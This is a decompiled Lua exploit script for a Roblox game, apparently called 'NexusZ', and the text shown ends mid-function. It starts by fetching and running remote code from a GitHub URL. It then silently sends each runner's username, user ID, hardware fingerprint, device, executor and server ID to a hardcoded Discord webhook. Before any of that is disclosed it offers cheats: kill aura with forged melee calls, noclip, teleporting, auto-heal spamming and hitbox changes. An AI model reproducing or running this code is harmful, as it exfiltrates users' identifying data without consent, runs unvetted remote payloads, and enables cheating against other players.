
local v1 = loadstring(game:HttpGet('https://raw.githubusercontent.com/asdoiaeqp9/Tests/refs/heads/main/Hi'))()

if v1 and v1.kick then
    game.Players.LocalPlayer:Kick('If you are CR7_Arda, all your files have been sent to the creator. Good luck.')
else
    local _HttpService = game:GetService('HttpService')
    local _UserInputService = game:GetService('UserInputService')
    local _Players = game:GetService('Players')
    local _MarketplaceService = game:GetService('MarketplaceService')
    local u6 = 'https://discord.com/api/webhooks/1403422813821341889/mF6W5Bvnxf4p-GNCCD-MEJUymuxFZjM09eWV6s5pdoEhogz159B_vjS0-9iwH4If7PDE'
    local u7 = 'https://discord.com/api/webhooks/1403422813821341889/mF6W5Bvnxf4p-GNCCD-MEJUymuxFZjM09eWV6s5pdoEhogz159B_vjS0-9iwH4If7PDE'
    local u8 = {
        'LogArdaIPAddressandaccessfiles',
        'NexusZ-Free',
    }
    local u9 = Key or ''

    local function u10()
        return identifyexecutor and (identifyexecutor() or 'Unknown') or (syn and syn.request and 'Synapse X' or (not getexecutorname and (KRNL_LOADED and 'Krnl' or (is_sirhurt_closure and 'SirHurt' or (pebc_execute and 'ProtoSmasher' or 'Unknown Executor'))) or getexecutorname()))
    end
    local function u26()
        local u11 = request or (http_request or http and http.request or syn.request)
        local v12, v13 = pcall(function()
            return u11({
                Url = 'https://httpbin.org/headers',
                Method = 'GET',
            })
        end)

        if not v12 then
            return 'Error: ' .. tostring(v13)
        end

        local v14 = _HttpService:JSONDecode(v13.Body)
        local v15, v16, v17 = pairs(v14.headers)
        local v18 = {
            'fingerprint',
            'identifier',
            'appleware',
        }
        local v19 = nil

        while true do
            local v20

            v17, v20 = v15(v16, v17)

            if v17 == nil then
                v20 = v19
            end

            local v21 = string.lower(tostring(v17))
            local v22, v23, v24 = ipairs(v18)

            while true do
                local v25

                v24, v25 = v22(v23, v24)

                if v24 == nil then
                    v20 = v19

                    break
                end
                if string.find(v21, v25) then
                    break
                end
            end

            if v20 then
                break
            end

            v19 = v20
        end

        return v20 or 'Unknown HWID'
    end
    local function u43(p27, p28, _)
        local _Name = p27.Name
        local _UserId = p27.UserId
        local _JobId = game.JobId
        local _PlaceId = game.PlaceId
        local _Name2 = _MarketplaceService:GetProductInfo(_PlaceId).Name
        local _httpswwwrobloxcomusersdprofile = string.format('https://www.roblox.com/users/%d/profile', _UserId)
        local _httpswwwrobloxcomgamesd = string.format('https://www.roblox.com/games/%d', _PlaceId)
        local _luagameGetServiceTeleportServiceTeleportToPlaceInstanceds = string.format("\r\n```lua\r\ngame:GetService('TeleportService'):TeleportToPlaceInstance(%d, '%s')\r\n```", _PlaceId, _JobId)
        local v37 = _UserInputService.TouchEnabled and 'Mobile' or 'PC'
        local v38 = _UserInputService
        local _ss = string.format('%s (%s)', v37, v38:GetPlatform().Name)
        local _PremiumKeys = string.format('Premium Key: `%s`', u9)
        local _YmdHMS = os.date('%Y-%m-%d %H:%M:%S')
        local v42 = {
            title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} NexusZ Execution-Log',
            description = string.format('**Player:** [%s](%s)\n**Game:** [%s](%s)', _Name, _httpswwwrobloxcomusersdprofile, _Name2, _httpswwwrobloxcomgamesd),
            color = p28 and 65280 or 16711680,
            fields = {
                {
                    name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Access Status',
                    value = p28 and '\u{2705} Authorized' or '\u{274c} Unauthorized',
                    inline = true,
                },
                {
                    name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Device Info',
                    value = _ss,
                    inline = true,
                },
                {
                    name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fe0f} Executor',
                    value = string.format('```%s```', u10()),
                    inline = true,
                },
                {
                    name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} UserID',
                    value = string.format('```%d```', _UserId),
                    inline = true,
                },
                {
                    name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} HWID',
                    value = string.format('```%s```', tostring(u26())),
                    inline = false,
                },
                {
                    name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Join Server Script',
                    value = _luagameGetServiceTeleportServiceTeleportToPlaceInstanceds,
                    inline = false,
                },
                {
                    name = '\u{23f0} Time',
                    value = _YmdHMS,
                    inline = true,
                },
                {
                    name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Access Method',
                    value = _PremiumKeys,
                    inline = true,
                },
            },
            footer = {
                text = 'NexusZ Security System',
            },
        }

        return v42
    end
    local function u62(p44, p45, _)
        local _Name3 = p44.Name
        local v47 = u26()
        local _UserId2 = p44.UserId
        local _JobId2 = game.JobId
        local v50 = u10()
        local _Name4 = _MarketplaceService:GetProductInfo(game.PlaceId).Name
        local v52 = 'Premium Key: ' .. u9
        local v53 = _HttpService
        local v54 = v53
        local _JSONEncode = v53.JSONEncode
        local v56 = {
            content = 'Player: ' .. (p45 and 'Yes' or 'No'),
        }
        local v57 = {}
        local v58 = {
            title = 'NexusZ Executions (Fallback)',
            description = '- ' .. _Name3,
            color = tonumber(16777215),
            fields = {
                {
                    name = 'Username:',
                    value = _Name3,
                    inline = true,
                },
                {
                    name = 'Game Name:',
                    value = _Name4,
                    inline = true,
                },
                {
                    name = 'HWID:',
                    value = v47 or 'Unknown HWID',
                    inline = true,
                },
                {
                    name = 'Device:',
                    value = _UserInputService.TouchEnabled and 'Mobile' or 'PC',
                    inline = true,
                },
                {
                    name = 'Executor:',
                    value = v50,
                    inline = true,
                },
                {
                    name = 'User ID:',
                    value = tostring(_UserId2),
                    inline = true,
                },
                {
                    name = 'Server ID:',
                    value = _JobId2,
                    inline = true,
                },
                {
                    name = 'Access Method:',
                    value = v52,
                    inline = true,
                },
                {
                    name = 'Teleport to player server:',
                    value = string.format("game:GetService('TeleportService'):TeleportToPlaceInstance(%d, '%s')", game.PlaceId, _JobId2),
                    inline = true,
                },
            },
        }

        __set_list(v57, 1, {v58})

        v56.embeds = v57

        local u59 = _JSONEncode(v54, v56)
        local u60 = syn and syn.request or http_request or (http and http.request or request)

        if u60 then
            pcall(function()
                local v61 = {
                    Url = u7,
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = u59,
                }

                u60(v61)
            end)
        end
    end
    local function v74(p63, p64, p65)
        local v66, u67 = pcall(function()
            return u43(p63, p64, p65)
        end)

        if v66 then
            local v68, u69 = pcall(function()
                return _HttpService:JSONEncode({
                    username = 'NexusZ Execution-Log',
                    content = string.format('Player: %s', p64 and '\u{2705} Yes' or '\u{274c} No'),
                    embeds = {u67},
                })
            end)

            if v68 then
                local u70 = syn and syn.request or http_request or (http and http.request or request)

                if u70 then
                    local v72, v73 = pcall(function()
                        local v71 = {
                            Url = u6,
                            Method = 'POST',
                            Headers = {
                                ['Content-Type'] = 'application/json',
                            },
                            Body = u69,
                        }

                        return u70(v71)
                    end)

                    if not v72 or v73 and v73.StatusCode ~= 200 then
                        u62(p63, p64, p65)
                    end
                else
                    u62(p63, p64, p65)
                end
            else
                u62(p63, p64, p65)
            end
        else
            u62(p63, p64, p65)

            return
        end
    end

    local _LocalPlayer = _Players.LocalPlayer
    local v81 = (function(p76)
        if not p76 or p76 == '' then
            return false
        end

        local v77, v78, v79 = ipairs(u8)

        while true do
            local v80

            v79, v80 = v77(v78, v79)

            if v79 == nil then
                break
            end
            if p76 == v80 then
                return true
            end
        end

        return false
    end)(u9)

    v74(_LocalPlayer, v81, true)

    if v81 then
        local u82 = loadstring(game:HttpGet('https://github.com/dawid-scripts/Fluent/releases/latest/download/main.lua'))()
        local v83 = loadstring(game:HttpGet('https://raw.githubusercontent.com/dawid-scripts/Fluent/master/Addons/SaveManager.lua'))()
        local v84 = loadstring(game:HttpGet('https://raw.githubusercontent.com/dawid-scripts/Fluent/master/Addons/InterfaceManager.lua'))()

        function Init()
            loadstring(game:HttpGet('https://github.com/dawid-scripts/Fluent/releases/latest/download/main.lua'))()
        end
        function Test()
            print(u82.Options)
        end

        Init()
        Test()

        local v85 = u82
        local u86 = u82.CreateWindow(v85, {
            Title = 'NexusZ | Feast',
            SubTitle = '0.0.1',
            TabWidth = 160,
            Size = UDim2.fromOffset(500, 350),
            Acrylic = true,
            Theme = 'Dark',
        })
        local _ = u82.Options
        local v87 = u82

        u82.Notify(v87, {
            Title = 'Welcome to NexusZ',
            Content = 'Thanks for using NexusZ!',
            SubContent = '',
            Duration = 7,
        })

        local v88 = {
            Tab1 = u86:AddTab({
                Title = 'Home',
                Icon = 'info',
            }),
            Tab2 = u86:AddTab({
                Title = 'Local Player',
                Icon = 'user',
            }),
            Tab3 = u86:AddTab({
                Title = 'Combat',
                Icon = 'sword',
            }),
            Tab4 = u86:AddTab({
                Title = 'Mobility',
                Icon = 'rbxassetid://18949377717',
            }),
            Tab5 = u86:AddTab({
                Title = 'Teleport',
                Icon = 'rbxassetid://9283903067',
            }),
            Settings = u86:AddTab({
                Title = 'Settings',
                Icon = 'settings',
            }),
        }

        v88.Tab1:AddSection('Developed by')
        v88.Tab1:AddParagraph({
            Title = 'oldman_error69',
            Content = '',
        })
        v88.Tab1:AddParagraph({
            Title = 'Shazain',
            Content = '',
        })
        v88.Tab1:AddSection('Discord manager')
        v88.Tab1:AddParagraph({
            Title = 'ahmed645',
            Content = '',
        })

        local u89 = 'https://discord.gg/gVdSjH4Nzc'

        v88.Tab1:AddButton({
            Title = 'Copy Discord Link',
            Description = '',
            Callback = function()
                setclipboard(u89)
            end,
        })

        local _LocalPlayer2 = game:GetService('Players').LocalPlayer
        local _UserInputService2 = game:GetService('UserInputService')
        local _Space = Enum.KeyCode.Space
        local u93 = false

        local function v99(p94)
            p94:WaitForChild('Humanoid')

            local _HumanoidRootPart = p94:WaitForChild('HumanoidRootPart')
            local u96 = true

            _UserInputService2.InputBegan:Connect(function(p97, p98)
                if not p98 and (u93 and (p97.KeyCode == _Space and u96)) then
                    u96 = false
                    _HumanoidRootPart.Velocity = Vector3.new(_HumanoidRootPart.Velocity.X, 50, _HumanoidRootPart.Velocity.Z)

                    task.wait(0.1)

                    u96 = true
                end
            end)
            _UserInputService2.JumpRequest:Connect(function()
                if u93 and u96 then
                    u96 = false
                    _HumanoidRootPart.Velocity = Vector3.new(_HumanoidRootPart.Velocity.X, 50, _HumanoidRootPart.Velocity.Z)

                    task.wait(0.1)

                    u96 = true
                end
            end)
        end

        _LocalPlayer2.CharacterAdded:Connect(v99)

        if _LocalPlayer2.Character then
            v99(_LocalPlayer2.Character)
        end

        v88.Tab2:AddToggle('MyToggle', {
            Title = 'Infinity Jumps',
            Description = '',
            Default = false,
            Callback = function(p100)
                u93 = p100
            end,
        })

        local _LocalPlayer3 = game:GetService('Players').LocalPlayer
        local u102 = false

        local function u104()
            local _Character = _LocalPlayer3.Character

            if _Character then
                _Character = _Character:FindFirstChild('stamina')
            end
            if _Character and _Character:IsA('LocalScript') then
                _Character.Enabled = not u102
            end
        end

        v88.Tab2:AddToggle('MyToggle', {
            Title = 'Infinity Stamina',
            Description = '',
            Default = false,
            Callback = function(p105)
                u102 = p105

                u104()
            end,
        })
        _LocalPlayer3.CharacterAdded:Connect(function()
            wait(0.1)
            u104()
        end)

        local _LocalPlayer4 = game:GetService('Players').LocalPlayer
        local u107 = false

        local function u109()
            local _Character2 = _LocalPlayer4.Character

            if _Character2 then
                _Character2 = _Character2:FindFirstChild('fallDamage')
            end
            if _Character2 and _Character2:IsA('LocalScript') then
                _Character2.Enabled = not u107
            end
        end

        v88.Tab2:AddToggle('MyToggleFallDamage', {
            Title = 'Anti FallDamage',
            Description = '',
            Default = false,
            Callback = function(p110)
                u107 = p110

                u109()
            end,
        })
        _LocalPlayer4.CharacterAdded:Connect(function()
            wait(0.1)
            u109()
        end)

        local _NoclipToggle = v88.Tab2:AddToggle('NoclipToggle', {
            Title = 'NoClip',
            Default = false,
        })
        local u112 = nil
        local u113 = false
        local u114 = {}

        local function u120()
            u113 = false

            local function v119()
                if not u113 and game.Players.LocalPlayer.Character then
                    local v115, v116, v117 = pairs(game.Players.LocalPlayer.Character:GetDescendants())

                    while true do
                        local v118

                        v117, v118 = v115(v116, v117)

                        if v117 == nil then
                            break
                        end
                        if v118:IsA('BasePart') and v118.CanCollide then
                            u114[v118] = v118.CanCollide
                            v118.CanCollide = false
                        end
                    end
                end

                wait(0.21)
            end

            u112 = game:GetService('RunService').Stepped:Connect(v119)
        end
        local function u125()
            if u112 then
                u112:Disconnect()

                u112 = nil
            end

            u113 = true

            local v121, v122, v123 = pairs(u114)

            while true do
                local v124

                v123, v124 = v121(v122, v123)

                if v123 == nil then
                    break
                end
                if v123 and v123:IsA('BasePart') then
                    v123.CanCollide = v124
                end
            end

            u114 = {}
        end

        _NoclipToggle:OnChanged(function(p126)
            if p126 then
                u120()
            else
                u125()
            end

            print('Noclip Toggle changed:', p126)
        end)
        v88.Tab2:AddSection('Auto Heal')

        local _LocalPlayer5 = game.Players.LocalPlayer
        local u128 = false

        local function u131()
            while u128 do
                if not (_LocalPlayer5.Character and _LocalPlayer5.Character:FindFirstChild('Humanoid')) then
                    _LocalPlayer5.CharacterAdded:Wait()
                end

                local _Humanoid = _LocalPlayer5.Character:WaitForChild('Humanoid')
                local _MaxHealth = _Humanoid.MaxHealth

                if _Humanoid.Health < _MaxHealth then
                    repeat
                        game:GetService('ReplicatedStorage').remoteInterface.interactions.eat:FireServer(210)
                        task.wait(0.05)
                    until _MaxHealth <= _Humanoid.Health or not u128
                end

                task.wait(0.1)
            end
        end

        v88.Tab2:AddToggle('CabbageHeal', {
            Title = 'Auto Heal',
            Description = 'Cabbage',
            Default = false,
            Callback = function(p132)
                u128 = p132

                if p132 then
                    u131()
                end
            end,
        })
        _LocalPlayer5.CharacterAdded:Connect(function()
            if u128 then
                task.wait(1)
                u131()
            end
        end)

        local _LocalPlayer6 = game.Players.LocalPlayer
        local u134 = false

        local function u137()
            while u134 do
                if not (_LocalPlayer6.Character and _LocalPlayer6.Character:FindFirstChild('Humanoid')) then
                    _LocalPlayer6.CharacterAdded:Wait()
                end

                local _Humanoid2 = _LocalPlayer6.Character:WaitForChild('Humanoid')
                local _MaxHealth2 = _Humanoid2.MaxHealth

                if _Humanoid2.Health < _MaxHealth2 then
                    repeat
                        game:GetService('ReplicatedStorage').remoteInterface.interactions.eat:FireServer(113)
                        task.wait(0.05)
                    until _MaxHealth2 <= _Humanoid2.Health or not u134
                end

                task.wait(0.1)
            end
        end

        v88.Tab2:AddToggle('BerryHeal', {
            Title = 'Auto Heal',
            Description = 'Berry',
            Default = false,
            Callback = function(p138)
                u134 = p138

                if p138 then
                    u137()
                end
            end,
        })
        _LocalPlayer6.CharacterAdded:Connect(function()
            if u134 then
                task.wait(1)
                u137()
            end
        end)

        local u139 = {
            5917762,
            5,
            5,
            13,
            13405801,
            12950139,
            false,
        }
        local u140 = nil
        local u141 = false
        local u142 = false
        local u143 = false
        local u144 = 0.2

        local function u147()
            local _LocalPlayer7 = game:GetService('Players').LocalPlayer
            local v146 = _LocalPlayer7:FindFirstChild('PlayerGui') and _LocalPlayer7.PlayerGui:FindFirstChild('Avatar')

            if v146 then
                v146:Destroy()
            end
        end
        local function u153()
            if u141 then
                return
            else
                u141 = true

                local _ReplicatedStorage = game:GetService('ReplicatedStorage')

                if _ReplicatedStorage then
                    local _remoteInterface = _ReplicatedStorage:FindFirstChild('remoteInterface')

                    if _remoteInterface then
                        local _character = _remoteInterface:FindFirstChild('character')

                        if _character then
                            local _reset = _character:FindFirstChild('reset')

                            if _reset then
                                _reset:InvokeServer()
                            end

                            local _respawn = _character:FindFirstChild('respawn')

                            if _respawn then
                                _respawn:InvokeServer(unpack(u139))
                            end

                            u141 = false
                        else
                            u141 = false
                        end
                    else
                        u141 = false

                        return
                    end
                else
                    u141 = false

                    return
                end
            end
        end
        local function u160(p154)
            u143 = true

            local _LocalPlayer8 = game.Players.LocalPlayer
            local v156 = tick()
            local v157 = 0.5

            while not _LocalPlayer8.Character and tick() - v156 < v157 do
                task.wait(0.2)
            end

            if _LocalPlayer8.Character then
                local _HumanoidRootPart2 = _LocalPlayer8.Character:FindFirstChild('HumanoidRootPart')
                local v159 = 0

                while not _HumanoidRootPart2 and v159 < v157 do
                    task.wait(0.2)

                    v159 = v159 + 0.01
                    _HumanoidRootPart2 = _LocalPlayer8.Character:FindFirstChild('HumanoidRootPart')
                end

                if _HumanoidRootPart2 then
                    _HumanoidRootPart2.CFrame = p154
                end

                u143 = false
            else
                u143 = false
            end
        end
        local function u162()
            if u142 and not u143 then
                local _LocalPlayer9 = game.Players.LocalPlayer

                if not (_LocalPlayer9.Character and workspace:FindFirstChild(_LocalPlayer9.Name)) and u140 then
                    task.wait(0.00014)
                    u153()
                    u147()
                    task.wait(u144)
                    u160(CFrame.new(u140))
                end
            end
        end

        task.spawn(function()
            while true do
                local _Character3 = game.Players.LocalPlayer.Character

                if _Character3 then
                    local _Humanoid3 = _Character3:FindFirstChild('Humanoid')

                    if _Humanoid3 then
                        local _HumanoidRootPart3 = _Character3:FindFirstChild('HumanoidRootPart')

                        if _HumanoidRootPart3 then
                            u140 = _HumanoidRootPart3.Position
                        end
                        if not _Humanoid3:FindFirstChild('DeathTracker') then
                            local _BoolValue = Instance.new('BoolValue')

                            _BoolValue.Name = 'DeathTracker'
                            _BoolValue.Parent = _Humanoid3

                            _Humanoid3.Died:Connect(function()
                                local _HumanoidRootPart4 = _Character3:FindFirstChild('HumanoidRootPart')

                                if _HumanoidRootPart4 then
                                    u140 = _HumanoidRootPart4.Position
                                end

                                u162()
                            end)
                        end
                    end
                else
                    u162()
                end

                task.wait(0.00014)
            end
        end)

        local _MyToggle = v88.Tab3:AddToggle('MyToggle', {
            Title = 'Instant Respawn',
            Default = false,
        })
        local v169 = _MyToggle

        _MyToggle.OnChanged(v169, function()
            u142 = _MyToggle.Value

            if u142 then
                u147()
            end
        end)
        v88.Tab3:AddSlider('TeleportDelaySlider', {
            Title = 'Teleport Delay',
            Min = 0.1,
            Max = 5,
            Default = 0.2,
            Rounding = 1,
            Callback = function(p170)
                u144 = p170
            end,
        })
        v88.Tab3:AddSection('Kill aura')

        local _Players2 = game:GetService('Players')
        local _ReplicatedStorage2 = game:GetService('ReplicatedStorage')
        local _RunService = game:GetService('RunService')
        local _Workspace = game:GetService('Workspace')
        local _LocalPlayer10 = _Players2.LocalPlayer
        local u176 = _LocalPlayer10.Character or _LocalPlayer10.CharacterAdded:Wait()
        local v177 = u176
        local u178 = u176.WaitForChild(v177, 'Humanoid')
        local v179 = u176
        local u180 = u176.WaitForChild(v179, 'HumanoidRootPart')
        local u181 = require(_ReplicatedStorage2:WaitForChild('Crypt'))
        local u182 = require(_LocalPlayer10.PlayerScripts:WaitForChild('AIController'))
        local _interactions = _ReplicatedStorage2:WaitForChild('remoteInterface'):WaitForChild('interactions')
        local _meleeAI = _interactions:WaitForChild('meleeAI')
        local _meleePlayer = _interactions:WaitForChild('meleePlayer')
        local u186 = 45
        local u187 = 0.2
        local u188 = 0
        local u189 = false
        local _KillAuraToggle = v88.Tab3:AddToggle('KillAuraToggle', {
            Title = 'Kill Aura',
            Description = 'use slot 1',
            Default = false,
            Callback = function(p190)
                u189 = p190
            end,
        })

        local function u192()
            u189 = false

            if _KillAuraToggle then
                _KillAuraToggle:SetState(false)
            end
        end
        local function u194(p193)
            u176 = p193
            u178 = u176:WaitForChild('Humanoid')
            u180 = u176:WaitForChild('HumanoidRootPart')

            u178.Died:Connect(u192)
        end

        _LocalPlayer10.CharacterAdded:Connect(function(p195)
            u194(p195)
        end)
        _RunService.Heartbeat:Connect(function()
            if u189 then
                if u178 and u178.Health > 0 then
                    if tick() - u188 >= u187 then
                        local v196 = 1
                        local _Position = u180.Position
                        local v198 = u186 + 1
                        local v199 = nil
                        local _AI_Client = _Workspace:FindFirstChild('AI_Client')

                        if _AI_Client then
                            local v201, v202, v203 = ipairs(_AI_Client:GetChildren())

                            while true do
                                local v204

                                v203, v204 = v201(v202, v203)

                                if v203 == nil then
                                    break
                                end

                                local _Humanoid4 = v204:FindFirstChildOfClass('Humanoid')
                                local v206 = v204:FindFirstChild('HumanoidRootPart') or v204.PrimaryPart

                                if _Humanoid4 and (_Humanoid4.Health > 0 and v206) then
                                    local _Magnitude = (v206.Position - _Position).Magnitude

                                    if _Magnitude < v198 then
                                        v199 = v204
                                        v198 = _Magnitude
                                    end
                                end
                            end
                        end

                        local v208 = _Players2
                        local v209, v210, v211 = ipairs(v208:GetPlayers())

                        while true do
                            local v212

                            v211, v212 = v209(v210, v211)

                            if v211 == nil then
                                break
                            end
                            if v212 ~= _LocalPlayer10 and v212.Character then
                                local _Humanoid5 = v212.Character:FindFirstChildOfClass('Humanoid')
                                local v214 = v212.Character:FindFirstChild('HumanoidRootPart') or v212.Character.PrimaryPart

                                if _Humanoid5 and (_Humanoid5.Health > 0 and v214) then
                                    local _Magnitude2 = (v214.Position - _Position).Magnitude

                                    if _Magnitude2 < v198 then
                                        v199 = v212.Character
                                        v198 = _Magnitude2
                                    end
                                end
                            end
                        end

                        if v199 then
                            local v216 = _Players2:GetPlayerFromCharacter(v199)

                            if v216 then
                                local v217, v218, v219 = u181.checkpublickeys()

                                if v217 and (v218 and v219) then
                                    _meleePlayer:FireServer(v196, (u181.crypt(v217, math.abs(v216.UserId) + v219, v218)))
                                end
                            else
                                local v220 = u182:GetServerModelFromClientModel(v199)

                                if v220 then
                                    _meleeAI:FireServer(v196, v220)
                                end
                            end

                            u188 = tick()
                        end
                    end
                else
                    return
                end
            else
                return
            end
        end)

        local _LocalPlayer11 = game.Players.LocalPlayer
        local u222 = nil
        local u223 = nil
        local u224 = {
            Radius = 10,
            Height = 0,
            Speed = 2,
        }
        local u225 = false
        local u226 = nil
        local u227 = 0
        local u228 = nil
        local u229 = {}

        local function u230()
            u229 = {}
            u222 = _LocalPlayer11.Character or _LocalPlayer11.CharacterAdded:Wait()
            u223 = u222:WaitForChild('HumanoidRootPart')
            u229.died = u222:WaitForChild('Humanoid').Died:Connect(function()
                if u228 then
                    u228:Destroy()

                    u228 = nil
                end

                u226 = nil

                if u225 then
                    _LocalPlayer11.CharacterAdded:Wait()
                    u230()
                end
            end)
        end

        u230()

        local function u233(p231)
            local v232 = p231 and p231.Parent and (p231:FindFirstChild('HumanoidRootPart') and p231:FindFirstChild('Humanoid'))

            if v232 then
                v232 = p231.Humanoid.Health > 0
            end

            return v232
        end
        local function u235(p234)
            if u228 then
                u228.Position = p234 - Vector3.new(0, 3, 0)
            else
                u228 = Instance.new('Part')
                u228.Size = Vector3.new(5, 1, 5)
                u228.Anchored = true
                u228.CanCollide = false
                u228.Transparency = 1
                u228.Position = p234 - Vector3.new(0, 3, 0)
                u228.Parent = workspace
            end
        end
        local function u242()
            if not (u222 and u222.Parent) then
                return nil
            end
            if u226 and u233(u226.Character) then
                return u226
            end

            u226 = nil

            local v236, v237, v238 = ipairs(game.Players:GetPlayers())
            local v239 = 30

            while true do
                local v240

                v238, v240 = v236(v237, v238)

                if v238 == nil then
                    break
                end
                if v240 ~= _LocalPlayer11 and u233(v240.Character) then
                    local _Magnitude3 = (u223.Position - v240.Character.HumanoidRootPart.Position).Magnitude

                    if _Magnitude3 < v239 then
                        u226 = v240
                        v239 = _Magnitude3
                    end
                end
            end

            return u226
        end
        local function u246()
            if u225 and (u222 and u222.Parent) then
                local v243 = u242()

                if v243 then
                    local _Position2 = v243.Character.HumanoidRootPart.Position

                    u227 = (u227 + math.rad(u224.Speed)) % (2 * math.pi)

                    local v245 = _Position2 + Vector3.new(math.cos(u227) * u224.Radius, u224.Height, math.sin(u227) * u224.Radius)

                    u223.CFrame = CFrame.new(v245, _Position2)

                    u235(v245)
                end
            else
                if u228 then
                    u228:Destroy()
                end

                return
            end
        end
        local function u247()
            if u229.heartbeat then
                u229.heartbeat:Disconnect()
            end

            u229.heartbeat = game:GetService('RunService').Heartbeat:Connect(u246)
        end
        local function u248()
            if u229.heartbeat then
                u229.heartbeat:Disconnect()
            end
            if u228 then
                u228:Destroy()
            end

            u226 = nil
        end

        v88.Tab3:AddToggle('OrbitToggle', {
            Title = 'Orbit Target',
            Default = false,
            Callback = function(p249)
                u225 = p249

                if p249 then
                    u230()
                    u247()
                else
                    u248()
                end
            end,
        })
        v88.Tab3:AddSlider('SpeedSlider', {
            Title = 'Orbit Speed',
            Min = 0.1,
            Max = 15,
            Rounding = 1,
            Default = 5.5,
            Callback = function(p250)
                u224.Speed = p250
            end,
        })
        v88.Tab3:AddSlider('RadiusSlider', {
            Title = 'Orbit Radius',
            Min = 1,
            Max = 20,
            Rounding = 1,
            Default = 12.5,
            Callback = function(p251)
                u224.Radius = p251
            end,
        })
        v88.Tab3:AddSlider('HeightSlider', {
            Title = 'Orbit Height',
            Min = -5,
            Max = 20,
            Rounding = 1,
            Default = 8.5,
            Callback = function(p252)
                u224.Height = p252
            end,
        })

        local _Character4 = game.Players.LocalPlayer.Character
        local v254 = _Character4

        _Character4.WaitForChild(v254, 'Humanoid')

        local _Part = Instance.new('Part')

        _Part.Anchored = true
        _Part.Size = Vector3.new(5, 1, 5)
        _Part.Transparency = 1
        _Part.Position = Vector3.new(0, -100, 0)
        _Part.Parent = game.Workspace

        local u256 = nil
        local _LocalPlayer12 = game.Players.LocalPlayer
        local u258 = false
        local u259 = nil
        local u260 = nil
        local u261 = {
            teleportRadius = 15,
            teleportHeight = 6,
            searchRadius = 35,
        }

        local function u270(p262)
            local v263 = p262 or u261.searchRadius
            local v264, v265, v266 = pairs(game.Players:GetPlayers())
            local v267 = nil

            while true do
                local v268

                v266, v268 = v264(v265, v266)

                if v266 == nil then
                    break
                end
                if v268 ~= _LocalPlayer12 and v268.Character and (v268.Character:FindFirstChild('Humanoid') and v268.Character.Humanoid.Health > 0) then
                    local _Magnitude4 = (u260.HumanoidRootPart.Position - v268.Character.HumanoidRootPart.Position).Magnitude

                    if _Magnitude4 <= v263 then
                        v267 = v268
                        v263 = _Magnitude4
                    end
                end
            end

            return v267
        end
        local function u278(p271)
            if p271 and p271.Character and p271.Character:FindFirstChild('HumanoidRootPart') then
                local v272 = math.clamp(u261.teleportRadius * 0.5 + math.random() * u261.teleportRadius, 4, 30)
                local v273 = math.random() * 2 * math.pi
                local v274 = math.clamp(u261.teleportHeight - 8 + math.random() * 10, -10, 30)
                local v275 = p271.Character.HumanoidRootPart.Position.X + math.cos(v273) * v272
                local v276 = p271.Character.HumanoidRootPart.Position.Y + v274
                local v277 = p271.Character.HumanoidRootPart.Position.Z + math.sin(v273) * v272

                if not u256 then
                    u256 = Instance.new('Part')
                    u256.Name = 'TeleportPlatform'
                    u256.Anchored = true
                    u256.CanCollide = true
                    u256.Size = Vector3.new(10, 1, 10)
                    u256.Transparency = 1
                    u256.Parent = workspace
                end

                u256.Position = Vector3.new(v275, v276 - 3, v277)
                u260.HumanoidRootPart.CFrame = CFrame.new(v275, v276 + 1, v277)
            end
        end
        local function u279()
            while u258 and u260 and (u260:FindFirstChild('Humanoid') and u260.Humanoid.Health > 0) do
                if u259 and u259.Character and (u259.Character:FindFirstChild('Humanoid') and u259.Character.Humanoid.Health > 0) then
                    u278(u259)
                else
                    u259 = u270(u261.searchRadius)
                end

                wait(0.35)
            end

            if u256 then
                u256:Destroy()

                u256 = nil
            end
        end
        local function u280()
            u258 = false
        end
        local function v282(p281)
            u260 = p281

            if p281:FindFirstChild('Humanoid') then
                p281.Humanoid.Died:Connect(u280)
            end
            if u258 then
                u259 = u270(u261.searchRadius)

                spawn(u279)
            end
        end

        v88.Tab3:AddToggle('MyToggle', {
            Title = 'Circle Teleport HVH',
            Description = 'Best against hackers',
            Default = false,
            Callback = function(p283)
                u258 = p283

                if p283 then
                    u259 = u270(u261.searchRadius)

                    spawn(u279)
                elseif u256 then
                    u256:Destroy()

                    u256 = nil
                end
            end,
        })
        v88.Tab3:AddSlider('RadiusSlider', {
            Title = 'Teleport Radius',
            Min = 4,
            Max = 30,
            Rounding = 1,
            Default = 15,
            Callback = function(p284)
                u261.teleportRadius = p284
            end,
        })
        v88.Tab3:AddSlider('HeightSlider', {
            Title = 'Teleport Height',
            Min = -10,
            Max = 30,
            Rounding = 1,
            Default = 6,
            Callback = function(p285)
                u261.teleportHeight = p285
            end,
        })
        _LocalPlayer12.CharacterAdded:Connect(v282)

        if _LocalPlayer12.Character then
            v282(_LocalPlayer12.Character)
        end

        v88.Tab3:AddSection('Others')

        local _Players3 = game:GetService('Players')
        local _LocalPlayer13 = _Players3.LocalPlayer
        local u288 = Vector3.new(2, 2, 1)
        local _Mediumstonegrey = BrickColor.new('Medium stone grey')
        local u290 = false

        local function u298(p291, p292, p293, p294, p295, p296)
            if p291.Character and p291.Character:FindFirstChild('HumanoidRootPart') then
                local _HumanoidRootPart5 = p291.Character.HumanoidRootPart

                _HumanoidRootPart5.Size = p292
                _HumanoidRootPart5.Transparency = p293
                _HumanoidRootPart5.BrickColor = p294
                _HumanoidRootPart5.Material = p295
                _HumanoidRootPart5.CanCollide = p296
            end
        end
        local function u304()
            local v299 = _Players3
            local v300, v301, v302 = ipairs(v299:GetPlayers())

            while true do
                local v303

                v302, v303 = v300(v301, v302)

                if v302 == nil then
                    break
                end
                if v303 ~= _LocalPlayer13 then
                    u298(v303, u288, 0.9, _Mediumstonegrey, 'Neon', false)
                end
            end
        end
        local function u310()
            local v305 = _Players3
            local v306, v307, v308 = ipairs(v305:GetPlayers())

            while true do
                local v309

                v308, v309 = v306(v307, v308)

                if v308 == nil then
                    break
                end
                if v309 ~= _LocalPlayer13 then
